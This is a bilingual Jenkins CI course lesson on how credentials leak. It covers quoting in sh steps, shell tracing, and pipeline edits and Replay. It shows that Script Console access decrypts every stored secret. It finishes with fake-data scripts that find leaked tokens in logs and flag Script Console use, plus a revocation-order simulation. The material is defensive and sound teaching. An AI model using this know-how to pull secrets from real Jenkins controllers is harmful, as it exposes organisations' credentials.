<tr><td>Limit the scope per folder</td><td>Store a credential in the folder of the jobs that need it, not globally</td></tr>
<tr><td>No credentials for unknown PRs</td><td>Builds of pull requests from strangers or forks get no secret, and run nothing from that PR inside a credential block. Check the trust settings of your multibranch source; do not assume that protecting the Jenkinsfile also protects the other files in the PR</td></tr>
<tr><td>Restrict Replay</td><td>It has its own permission, <code>Run / Replay</code>, which <code>Job / Configure</code> implies: give neither to people who should not read the job's secrets</td></tr>
<tr><td>Review the Jenkinsfile</td><td>Require review before merging changes to the Jenkinsfile and the scripts it calls, especially on branches that deploy. Review does not cover Replay or a branch that is built before it is reviewed</td></tr>
</tbody>
</table>

<h3>Script Console: whoever can open it can read every secret</h3>
<p>The <strong>Script Console</strong> is a page under Manage Jenkins (path <code>/script</code>): paste Groovy, press Run, and the code runs <em>inside the Jenkins process on the controller</em> (the coordinating machine). It is a legitimate troubleshooting tool, like the master key of the dispatch room. According to the official documentation:</p>
<ul>
<li>Access is controlled by <code>Administer</code> (administration of the whole system).</li>
<li>From there you can run operating system commands on the controller and agents, read files Jenkins can read, and <strong>decrypt configured credentials</strong>.</li>
<li>It has no control that restrains an administrator. Granting Script Console access is essentially granting administrator rights.</li>
<li>It can be called remotely with a POST request to <code>/script</code> or <code>/scriptText</code>. So a leaked API token of an admin also opens this path.</li>
</ul>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Folders, scopes, withCredentials</div><div class="lz-nsub">Stop jobs of other teams, not someone who edits a job that is allowed to use the credential.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Masking ****</div><div class="lz-nsub">Stops accidental exposure in logs.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Administer / Script Console</div><div class="lz-nsub">Goes around both layers above.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Reading JENKINS_HOME or a backup with the full key set</div><div class="lz-nsub">No Jenkins login needed (lesson 1.3).</div></div></div>
</div>
<p>This lesson deliberately gives no code that dumps credentials to the screen. You do not need it to understand, and you must not run it on a company Jenkins. On <strong>your own lab</strong>, two harmless lines are enough to see where code runs:</p>
<pre><code class="language-text">println Jenkins.get().getNumExecutors()
println "whoami".execute().text</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> open Manage Jenkins → Script Console, paste the two lines, press Run. The result shows the controller's executor count and the operating system account running Jenkins (it should not be <code>root</code>; the documentation says never to run Jenkins as <code>root</code>). <strong>Done when:</strong> you can explain why a line typed on a web page runs on the server.</p></div>
<p><strong>Real incident:</strong> CVE-2024-23897 (advisory dated 24 January 2024) allowed arbitrary file reads on the controller through the CLI (command line interface). One consequence listed in the advisory is decrypting secrets stored in Jenkins. Nobody had to ask for administrator rights. Lesson: patch the controller according to advisories (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">lesson 5.3</a>) even when permissions are tight.</p>

<h3>Who holds the master key, and who has used it?</h3>
<p>Two questions an operations team must be able to answer. First: read the permission configuration. If Jenkins is built with JCasC (Configuration as Code, YAML-file configuration, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">lesson 5.2</a>) and the Matrix Authorization plugin, the answer is in one file. Save <code>quyen.yaml</code>:</p>
<pre><code class="language-yaml"># JCasC fragment (Jenkins configuration as YAML) of a FAKE controller, permissions wrong on purpose
jenkins:
  authorizationStrategy:
    globalMatrix:
      entries:
        - user:
            name: "truong-nhom"
            permissions:
              - "Overall/Administer"
        - user:
            name: "intern-moi"
            permissions:
              - "Overall/Administer"
        - group:
            name: "authenticated"
            permissions:
              - "Overall/Read"
              - "Job/Build"</code></pre>
<p>Second: read the access log of the reverse proxy (the server in front, for example nginx). First know what this log can and cannot say. With nginx, the user field is filled only when the request carries HTTP Basic credentials (for example a call using an API token, or a proxy that does the authentication itself). A POST from a browser logged in through the Jenkins form or SSO (single sign-on) carries only a session cookie, so the field shows <code>-</code>. In this <strong>fake</strong> <code>access.log</code>, the named lines assume the proxy could record the user; the <code>- -</code> line is such a browser session. Save it:</p>
<pre><code class="language-text">10.0.0.5 - truong-nhom [08/Dec/2026:09:12:01 +0700] "GET /job/labflow-deploy/41/console HTTP/1.1" 200 5120
10.0.0.9 - intern-moi [08/Dec/2026:09:30:44 +0700] "GET /script HTTP/1.1" 200 8330
10.0.0.9 - intern-moi [08/Dec/2026:09:31:10 +0700] "POST /script HTTP/1.1" 200 9012
203.0.113.7 - robot-cu [08/Dec/2026:23:58:02 +0700] "POST /scriptText HTTP/1.1" 200 311
10.0.0.5 - truong-nhom [08/Dec/2026:10:02:19 +0700] "POST /job/labflow-deploy/build HTTP/1.1" 201 0
10.0.0.12 - - [08/Dec/2026:11:15:07 +0700] "POST /script HTTP/1.1" 200 4021</code></pre>
<pre><code class="language-javascript">// REAL run on FAKE data: who has Administer, and who SENT code to the Script Console.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const { entries } = yaml.load(doc('quyen.yaml')).jenkins.authorizationStrategy.globalMatrix;
const admin = entries
  .map((e) =&gt; ({ kieu: e.user ? 'người' : 'nhóm', ...(e.user ?? e.group) }))
  .filter((e) =&gt; e.permissions.includes('Overall/Administer'));

console.log('== ai có Overall/Administer (tức mở được Script Console)');
for (const a of admin) console.log(&#96;  &#36;{a.kieu} &#36;{a.name}&#96;);

console.log('== request GỬI mã tới Script Console trong access log');
for (const d of doc('access.log').split('&#92;n')) {
  const m = d.match(/^(&#92;S+) - (&#92;S+) &#92;[([^&#92;]]+)&#92;] "POST (&#92;S*&#92;/(?:script|scriptText)&#92;/?) /);
  if (!m) continue;
  const [, ip, ai, luc, duong] = m;
  const coQuyen = admin.some((a) =&gt; a.name === ai);
  // "-" = the proxy recorded no name (e.g. form/SSO login, only a session cookie)
  const ghiChu = ai === '-' ? '  (không rõ ai: tra Audit Trail, đối chiếu IP và giờ)'
    : coQuyen ? '' : '  (KHÔNG có trong danh sách admin!)';
  console.log(&#96;  &#36;{luc.slice(0, 20)} &#36;{ai} từ &#36;{ip} -&gt; &#36;{duong}&#36;{ghiChu}&#96;);
}</code></pre>
<div class="out">== ai có Overall/Administer (tức mở được Script Console)
  người truong-nhom
  người intern-moi
== request GỬI mã tới Script Console trong access log
  08/Dec/2026:09:31:10 intern-moi từ 10.0.0.9 -&gt; /script
  08/Dec/2026:23:58:02 robot-cu từ 203.0.113.7 -&gt; /scriptText  (KHÔNG có trong danh sách admin!)
  08/Dec/2026:11:15:07 - từ 10.0.0.12 -&gt; /script  (không rõ ai: tra Audit Trail, đối chiếu IP và giờ)</div>
<p>Four things to question: <code>intern-moi</code> ("new intern") has no reason to be an admin; <code>intern-moi</code> sent code; and <code>robot-cu</code> ("old robot account") sent code near midnight from an unfamiliar address although it is not on the list (<code>KHÔNG có trong danh sách admin</code> = not on the admin list). The <code>robot-cu</code> line could mean the configuration changed afterwards, or the permission comes through a group this reading does not expand. Either way, investigate. <code>GET /script</code> only opens the page, so the program skips it. Fourth, someone at <code>10.0.0.12</code> sent code and the log does not say who (<code>không rõ ai</code> = unknown person: check Audit Trail, match IP and time).</p>
<p>Limits: an access log says <em>which address called which path, when</em>; it says <em>who</em> only if the proxy recorded a name, and never what code ran. For actions done in the web interface, use the Audit Trail plugin (records who performed which operation; its option to log Groovy scripts is on by default according to its plugin page), or match IP and time against other records (VPN, SSO login logs). Audit Trail only has records from the time it was installed. And someone who already has admin rights can change the logging configuration itself, so audit logs should be shipped to another machine.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — granting Administer quickly because "I need to install one plugin".</strong> Installing plugins, opening the Script Console and reading every secret come with the same permission. The same goes for "logged-in users can do anything": every account is an admin. Avoid it: very few people with Administer, permissions per folder (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">lesson 5.5</a>), ask the person on duty for admin tasks.</p></div>

<h3>Leaked: find out where it went</h3>
<p>Each build log lives on the controller as <code>JENKINS_HOME/jobs/&lt;job&gt;/builds/&lt;number&gt;/log</code> (jobs inside folders or multibranch projects have extra directory levels, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>). The program below builds a fake log tree and searches it two ways. The fake token is assembled at run time; values are never printed. Needs <strong>gitleaks</strong> (a secret scanner):</p>
<pre><code class="language-javascript">// REAL run on a FAKE log directory (shaped like JENKINS_HOME/jobs/&lt;job&gt;/builds/&lt;n&gt;/log).
// Goal: learn which builds hold the secret, WITHOUT printing the value.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const nha = fs.mkdtempSync(fileURLToPath(new URL('tam-home-', import.meta.url)));
const chu = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const ngau = (n) =&gt; Array.from({ length: n }, () =&gt; chu[crypto.randomInt(chu.length)]).join('');
const matKhau = 'gia-' + ngau(14);            // home-made password: no recognisable shape
const token = 'gh' + 'p_' + ngau(36);         // FAKE token shaped like a GitHub token

const ghi = (job, so, noiDung) =&gt; {
  const d = path.join(nha, 'jobs', job, 'builds', String(so));
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'log'), noiDung);
};
ghi('labflow-test', 11, '+ npm ci&#92;n+ npm test&#92;n');
ghi('labflow-deploy', 41, &#96;+ . /tmp/x&#92;n++ DB_PASSWORD=&#36;{matKhau}&#92;n&#96;);
ghi('labflow-deploy', 42, &#96;+ git clone https://ci:&#36;{token}@git.example.invalid/labflow.git&#92;n&#96;);
ghi('labflow-deploy', 43, &#96;Authorization: Basic &#36;{Buffer.from('ci:' + matKhau).toString('base64')}&#92;n&#96;);

// the forms of ONE known secret
const cacDang = (user, s) =&gt; ({
  'nguyên văn': s,
  'base64': Buffer.from(s).toString('base64'),
  'base64 của user:bí-mật': Buffer.from(&#96;&#36;{user}:&#36;{s}&#96;).toString('base64'),
});
const tim = (ten, s) =&gt; {
  console.log(&#96;== tìm theo giá trị đã biết: &#36;{ten}&#96;);
  let n = 0;
  for (const t of fs.readdirSync(nha, { recursive: true }).filter((x) =&gt; x.endsWith('log')).sort()) {
    const noi = fs.readFileSync(path.join(nha, t), 'utf8');
    for (const [dang, v] of Object.entries(cacDang('ci', s))) {
      if (noi.includes(v)) { console.log(&#96;  &#36;{t} (&#36;{dang})&#96;); n++; }
    }
  }
  console.log(&#96;  số chỗ: &#36;{n}&#96;);
};

try {
  tim('DB_PASSWORD', matKhau);
  tim('GIT_TOKEN', token);
  const bc = path.join(nha, 'bc.json');
  spawnSync('gitleaks', ['dir', '--no-banner', '--redact', '--report-format', 'json', '--report-path', bc, path.join(nha, 'jobs')], { encoding: 'utf8' });
  const ds = JSON.parse(fs.readFileSync(bc, 'utf8'));
  console.log('== gitleaks dir (không biết trước giá trị, chỉ đoán theo hình dạng)');
  for (const p of ds) console.log(&#96;  &#36;{path.relative(nha, p.File)} luật &#36;{p.RuleID}&#96;);
  console.log(&#96;  số phát hiện: &#36;{ds.length}&#96;);
} finally {
  fs.rmSync(nha, { recursive: true, force: true });
}</code></pre>
<p>(<code>tìm theo giá trị đã biết</code> = search by known value, <code>nguyên văn</code> = verbatim, <code>số chỗ</code> = number of places, <code>số phát hiện</code> = findings.)</p>
<div class="out">== tìm theo giá trị đã biết: DB_PASSWORD
  jobs/labflow-deploy/builds/41/log (nguyên văn)
  jobs/labflow-deploy/builds/43/log (base64)
  jobs/labflow-deploy/builds/43/log (base64 của user:bí-mật)
  số chỗ: 3
== tìm theo giá trị đã biết: GIT_TOKEN
  jobs/labflow-deploy/builds/42/log (nguyên văn)
  số chỗ: 1
== gitleaks dir (không biết trước giá trị, chỉ đoán theo hình dạng)
  jobs/labflow-deploy/builds/42/log luật github-pat
  jobs/labflow-deploy/builds/41/log luật generic-api-key
  số phát hiện: 2</div>
<p>Reading the result:</p>
<ul>
<li>Searching by <strong>known value</strong>, encoded forms included, also finds build 43 where the password sits in a Basic header. Build 43 shows two lines because the <code>ci:</code> prefix is exactly 3 bytes, so the Base64 of the password alone appears whole inside the Base64 of the pair.</li>
<li><strong>gitleaks</strong> guesses by shape: in this run it caught builds 41 and 42, not build 43. Values are random, so on another run the result of the generic rule (<code>generic-api-key</code>) may differ.</li>
<li>For real work, never pass the secret as a command line argument (<code>grep PASSWORD-VALUE …</code> stays in shell history and the process table). Read it from an environment variable or a tightly permissioned file.</li>
</ul>
<p>Logs are not the only place. Also check: archived artifacts, test reports, workspaces on agents, emails or chat messages with logs attached, log collection systems, and backups.</p>

<h3>Revocation: the order decides everything</h3>
<p>A newcomer's first reflex is to delete the log. This simulation shows what that changes for someone who already copied the token. The token issuer is fake; the HTTP requests on <code>127.0.0.1:20411</code> are real (<code>kẻ cầm bản chép</code> = whoever holds the copy):</p>
<pre><code class="language-javascript">// SIMULATED token issuer; HTTP requests on 127.0.0.1 are real. Which order stops whoever has the token?
import http from 'node:http';
import crypto from 'node:crypto';

const CONG = 20411;
const moi = () =&gt; 'gia-' + crypto.randomBytes(8).toString('hex');
const hopLe = new Set(); // issuer: tokens that still work
const may = http.createServer((req, res) =&gt; {
  res.statusCode = hopLe.has((req.headers.authorization ?? '').slice(7)) ? 200 : 401;
  res.end();
});
const goi = async (t) =&gt;
  (await fetch(&#96;http://127.0.0.1:&#36;{CONG}/deploy&#96;, { headers: { authorization: &#96;Bearer &#36;{t}&#96; } })).status;

const cu = moi();
hopLe.add(cu);
let khoJenkins = cu;            // credential value in the store
let logBuild = &#96;token=&#36;{cu}&#96;;   // the leaked log line
const keCap = cu;               // someone copied it before you noticed

const bao = async (viec) =&gt;
  console.log(&#96;&#36;{viec.padEnd(34)} | kẻ cầm bản chép: HTTP &#36;{await goi(keCap)} | pipeline: HTTP &#36;{await goi(khoJenkins)}&#96;);

const hen = setTimeout(() =&gt; process.exit(1), 10000);
try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  console.log('MÔ PHỎNG (không phải dịch vụ thật) — 200 là vào được, 401 là bị từ chối');
  await bao('0. vừa phát hiện lộ');
  logBuild = '';
  await bao('1. xoá log của build');
  const tokenMoi = moi();
  hopLe.add(tokenMoi);
  khoJenkins = tokenMoi;
  await bao('2. cấp token mới, cập nhật kho');
  hopLe.delete(cu);
  await bao('3. thu hồi token cũ ở nơi cấp');
} finally {
  clearTimeout(hen);
  may.closeAllConnections();
  may.close();
}</code></pre>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — 200 là vào được, 401 là bị từ chối
0. vừa phát hiện lộ                | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
1. xoá log của build               | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
2. cấp token mới, cập nhật kho     | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
3. thu hồi token cũ ở nơi cấp      | kẻ cầm bản chép: HTTP 401 | pipeline: HTTP 200</div>
<p>Only step 3, revoking <strong>at the issuer</strong>, turns <code>200</code> into <code>401</code> for the holder of the copy. Neither deleting the log nor adding a new token kills the old one. The simulation ignores: tokens that expire on their own, and login sessions already opened with the old token (end those separately if the service creates sessions).</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Report now</span><span class="lz-d">Tell the person responsible. Note time, job, build number. Do not paste the value into chat.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Cut access</span><span class="lz-d">Issue a new one, update the Jenkins store (keep the ID), revoke the old one. If urgent, revoke first and accept a red pipeline.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Check for use</span><span class="lz-d">Read the issuer's logs: who used it, from where, since when.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Clean copies</span><span class="lz-d">Delete build/log, artifacts, workspaces; remember backups and log collectors.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Fix the cause</span><span class="lz-d">Fix the leaking line, check similar jobs, write it down.</span></div>
</div>
<table>
<thead><tr><th>What leaked</th><th>Revoking means</th><th>Often missed</th></tr></thead>
<tbody>
<tr><td>API token</td><td>Revoke it at the service that issued it</td><td>Only changing it in Jenkins</td></tr>
<tr><td>SSH key</td><td>Remove the public key from <code>authorized_keys</code> (the list of keys allowed in) on every server, create a new pair</td><td>Deleting the Jenkins credential while the server still accepts the old key</td></tr>
<tr><td>Database password</td><td>Change it, update every application using it, close old connections if needed</td><td>Forgetting a service that shares the account</td></tr>
<tr><td>A whole <code>.env</code> file</td><td>Change <em>every</em> value in the file</td><td>Only changing the line seen in the log</td></tr>
<tr><td>Suspected stranger in the Script Console or reading JENKINS_HOME</td><td>Treat <strong>every</strong> credential and API token on the controller as leaked; consider rebuilding a clean controller</td><td>Only changing the "suspected" credential</td></tr>
</tbody>
</table>
<p>If the secret reached Git, add history removal, after revoking (↪ <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>).</p>

<h3>The three platforms side by side</h3>
<table>
<thead><tr><th>Leak path</th><th>Jenkins</th><th>GitHub Actions</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Value pasted into the command before the shell runs</td><td>Groovy double-quoted string</td><td><code>&#36;{{ … }}</code> written directly in <code>run:</code></td><td>The shell reads variables; take care when building commands with <code>eval</code></td></tr>
<tr><td>Log masking</td><td><code>****</code> for bound values</td><td><code>***</code> for secrets</td><td>Only variables set as masked; requires a single line, no spaces, at least 8 characters</td></tr>
<tr><td>Whoever edits the pipeline can read secrets</td><td>Yes, without Administer: a branch or PR that gets built, or Replay; every credential the job can reach</td><td>Yes: whoever can edit a workflow that receives the secrets</td><td>Yes: whoever can change a pipeline that receives the variables</td></tr>
<tr><td>Administrative master key</td><td>Script Console on your team's controller</td><td>Repository and organisation administrators, who control secrets and protection rules</td><td>Administrators of a self-hosted instance</td></tr>
</tbody>
</table>
<p>GitLab's documentation also says masking is not guaranteed against someone doing it on purpose. GitLab variables are covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>. Removing long-lived secrets from Jenkins altogether is the subject of <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">lesson 4.4</a>.</p>

<h3>Try it on your Jenkins lab</h3>
<p>Fake values only. Create (again) a Secret text credential with ID <code>labflow-thu-token</code> and a made-up value, create a Pipeline job, paste:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Hai loai nhay') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh "true &#36;{API_TOKEN}"
          sh 'true "$API_TOKEN"'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> both steps green; the shell trace shows <code>****</code> instead of the value in both; the log also has a warning about Groovy String interpolation naming <code>sh</code> and <code>API_TOKEN</code>. <strong>Done when:</strong> you delete the double-quoted line, run again, and the warning is gone.</p></div>

<h3>What if…?</h3>
<ul>
<li><strong>What if</strong> one command needs both a Groovy variable and a secret? Put the Groovy variable into the environment with <code>withEnv</code> (a step that sets environment variables for a block) and keep single quotes. Do not switch to double quotes.</li>
<li><strong>What if</strong> the agent runs Windows? <code>bat</code> and <code>powershell</code> read variables differently (<code>%X%</code>, <code>&#36;env:X</code>), but the rule stays: single-quoted Groovy string. For <code>bat</code>, the plugin page suggests starting with <code>@echo off</code>.</li>
<li><strong>What if</strong> the secret leaked into the log of a job only three people can see? Revoke anyway. You do not know where the log was copied, backed up or collected.</li>
<li><strong>What if</strong> the script starts with <code>#!/bin/bash</code>? Then there is no automatic <code>-xe</code>: no trace, but also no "stop on error". Write <code>set -euo pipefail</code> yourself.</li>
</ul>

<h3>What about cuongthai.com?</h3>
<div class="note-ct"><p>cuongthai.com has no Jenkins: secrets sit in a <code>.env</code> file on the VPS, images are built on a home machine, deployment is a script run by hand. So there is no Script Console to worry about. But leak path 2 can still happen in exactly the same way: if a script loads <code>.env</code> and you debug it with <code>bash -x</code>, every value shows on screen and in whatever log file catches it. The "master key" role there is whoever can SSH into the VPS. Moving to Jenkins is only worth it when several people need to deploy without holding SSH; you then take on a new master key to guard.</p></div>

<h3>How companies do it</h3>
<ul>
<li>Jenkinsfiles are reviewed like code: double-quoted strings in <code>sh</code>, <code>cat</code> on a secret file and <code>curl -v</code> get sent back.</li>
<li>The secret interpolation mode can be set to <code>fail</code> so the warning cannot be ignored.</li>
<li>Administer only for a few operators; the Script Console is used during incidents, with a witness or a ticket.</li>
<li>There is a "leaked secret" runbook (handling guide): who can revoke which kind, whom to call out of hours. On an outsourcing project the contract may require informing the customer, so an intern <strong>reports immediately</strong> and does not quietly delete the log.</li>
<li>Tasks often given to newcomers: "search the Jenkinsfiles for secret interpolation" and "add <code>set +x</code> to the steps that load <code>.env</code>".</li>
</ul>

<h3>Interview questions</h3>
<p><strong>1. (Intern/fresher) "How does <code>sh "…&#36;{TOKEN}"</code> differ from <code>sh '…&#36;TOKEN'</code>?"</strong> Sample answer: "With double quotes Groovy substitutes the value before sending the command; with single quotes the shell reads the environment variable. Double quotes paste the secret into the script text, so a pasted value can inject commands, and Jenkins warns. Single quotes do not hide arguments: with an external program such as curl, both forms put the token on its command line, so I feed it through stdin or a config file." Follow-up: <em>both logs show ****, why care?</em> Because masking only acts on the log. Common mistake: "Jenkins masks it, so they are the same".</p>
<p><strong>2. (Intern/fresher) "You find a token in the Console Output. What do you do?"</strong> Sample answer: "Report it to the owner, revoke and reissue at the issuer, check whether the old token was used, then clean the log and fix the pipeline." Follow-up: <em>can I delete the build first?</em> Yes, but it does not replace revocation. Common mistake: answering only "delete the log".</p>
<p><strong>3. (1–2 years) "You use single quotes. How can the secret still leak?"</strong> Sample answer: "<code>set -x</code> while loading a secret file, transformed values, files and artifacts, network requests, arguments of child programs." Follow-up: <em>how do you keep it out of arguments?</em> Pass it through stdin or a tightly permissioned config file, if the tool supports it. Common mistake: believing <code>set +x</code> covers every case.</p>
<p><strong>4. (3+ years) "A Jenkins admin account is taken over. Blast radius and plan?"</strong> Sample answer: "Treat every secret on the controller as leaked, and the agents it drives too. Isolate the controller, keep logs as evidence, revoke by importance, rebuild from configuration in Git, review the logs of target systems." Follow-up: <em>why not just change the admin password?</em> Because the Script Console runs arbitrary code, so a back door may exist and secrets may already be taken. Common mistake: "credentials are encrypted, so we are safe".</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 01-nhay.mjs</code> and <code>node 02-ps.mjs</code>. Before reading, guess which lines say yes.</li>
<li>In <code>Jenkinsfile.ro-ri</code>, change line C to <code>sh 'echo ghi-chu: "$GHI_CHU"'</code> and line A to single quotes outside with double quotes around the header: <code>sh 'curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/a'</code>. Run <code>node 04-soi.mjs Jenkinsfile.ro-ri</code>. Careful: 0 only means there is no Groovy interpolation left (that this tool can see); lines A and B still put the token on <code>curl</code>'s command line. To keep the token out of the arguments, use <code>printf … | curl -K -</code> as in <code>Jenkinsfile.da-sua</code>.</li>
<li>In <code>nap-env.sh</code>, add <code>set +x</code> at the top, then run <code>node 03-set-x.mjs</code>.</li>
<li>In <code>quyen.yaml</code>, replace <code>intern-moi</code>'s <code>- "Overall/Administer"</code> with <code>- "Overall/Read"</code>, run <code>node 06-ai-mo-duoc.mjs</code>, and explain the newly flagged line.</li>
<li>Write a 5-line runbook for "the deploy SSH key was <code>cat</code>-ed into the log", including the action on the server.</li>
</ol>
<p><strong>Done when:</strong> after step 2 the program prints <code>số dòng phải sửa: 0</code>; after step 3 both scripts print <code>mật khẩu nằm trong log: KHÔNG</code>; after step 4 the <code>POST</code> line of <code>intern-moi</code> carries <code>KHÔNG có trong danh sách admin</code>; the runbook includes removing the public key from <code>authorized_keys</code>.</p></div>
<p>🛠 Project milestone 4 (the LabFlow pipeline keeping secrets out of logs) is completed in the <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">chapter 4 lab</a>.</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">String interpolation</span><span class="v">Pasting a variable's value into a string before the string is used.</span></div>
<div class="kv"><span class="k">Command injection</span><span class="v">Data supplied by someone else being read by the shell as a command.</span></div>
<div class="kv"><span class="k">xtrace, set -x</span><span class="v">The shell prints each expanded command before running it.</span></div>
<div class="kv"><span class="k">Script Console</span><span class="v">Runs arbitrary Groovy inside Jenkins; needs Administer.</span></div>
<div class="kv"><span class="k">Replay</span><span class="v">Runs an existing Pipeline build again with an edited script, without a commit.</span></div>
<div class="kv"><span class="k">Revoke</span><span class="v">Make the old secret useless at the place that issued it.</span></div>
<div class="kv"><span class="k">Rotate</span><span class="v">Issue a new value, move users to it, revoke the old one.</span></div>
<div class="kv"><span class="k">Audit log</span><span class="v">A record of who did what, and when.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A command with a secret or outside data: <strong>single-quoted</strong> Groovy string, let the shell read the variable; for external programs, also pass secrets through stdin or a config file, not arguments.</li>
<li><code>****</code> masking only acts on the log; it does not protect the process table, files or network requests.</li>
<li>The <code>sh</code> step enables <code>-xe</code> by default; put <code>set +x</code> before loading or handling a secret.</li>
<li>Whoever can edit a job's pipeline can read the credentials it reaches; whoever has Administer can read every secret through the Script Console.</li>
<li>Once leaked, revoke at the issuer; deleting the log does not kill the old secret.</li>
<li>If the controller may be compromised, treat every secret on it as leaked.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">String interpolation, why never with credentials, and injection via interpolation.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — sh</span><span class="lc-sub">The default shell flags, returnStdout and returnStatus.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/script-console/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Script Console</span><span class="lc-sub">Who can use it, what it reaches, and remote access.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/blog/2019/02/21/credentials-masking/" target="_blank" rel="noopener">
  <span class="lc-ico">🙈</span>
  <span class="lc-body"><span class="lc-title">Limitations of Credentials Masking</span><span class="lc-sub">Official blog post: what masking cannot stop.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Credentials Binding plugin</span><span class="lc-sub">Quoting advice, set +x, and past security warnings.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/access-control/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Access control</span><span class="lc-sub">Overall/Administer and the common permission mistakes.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/audit-trail/" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">Audit Trail plugin</span><span class="lc-sub">Records user operations, including Groovy script usage.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Security Advisory 2024-01-24</span><span class="lc-sub">CVE-2024-23897: arbitrary file read through the CLI.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">The secret scanner used in the log demo.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Bài 4.3 · Bí mật rò thế nào</span>
<h2>Một dấu nháy, một cờ in vết và một quyền quản trị: ba đường làm bí mật rời kho Jenkins dù credential đã cất đúng chỗ</h2>
<p class="lead">Bài này trả lời: vì sao <code>sh "…"</code> và <code>sh '…'</code> khác nhau một trời một vực, <code>set -x</code> (in vết từng lệnh) in ra những gì, ai mở được Script Console (ô chạy mã ngay trong Jenkins) thì với tới đâu, và khi đã lộ thì làm gì theo thứ tự nào. Học xong, bạn soát được một Jenkinsfile, tìm được build nào đã in bí mật, và nói được kế hoạch thu hồi.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): bạn được giao "sửa stage gọi API đang đỏ". Bạn thêm vài dòng gỡ lỗi, build xanh, ai cũng vui. Hai ngày sau người hướng dẫn hỏi vì sao mật khẩu cơ sở dữ liệu nằm trong Console Output (màn hình log của build). Bạn không hề viết <code>echo</code> mật khẩu. Thứ in nó ra là shell.</p>

<h3>Nối với bài trước</h3>
<p>Nhắc lại <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">bài 4.2</a>: credential (bản ghi bí mật trong kho Jenkins) được mượn bằng <code>withCredentials</code>, chỉ sống trong khối; giá trị của biến bí mật hiện thành <code>****</code>, còn <em>nội dung</em> secret file thì không được che.</p>
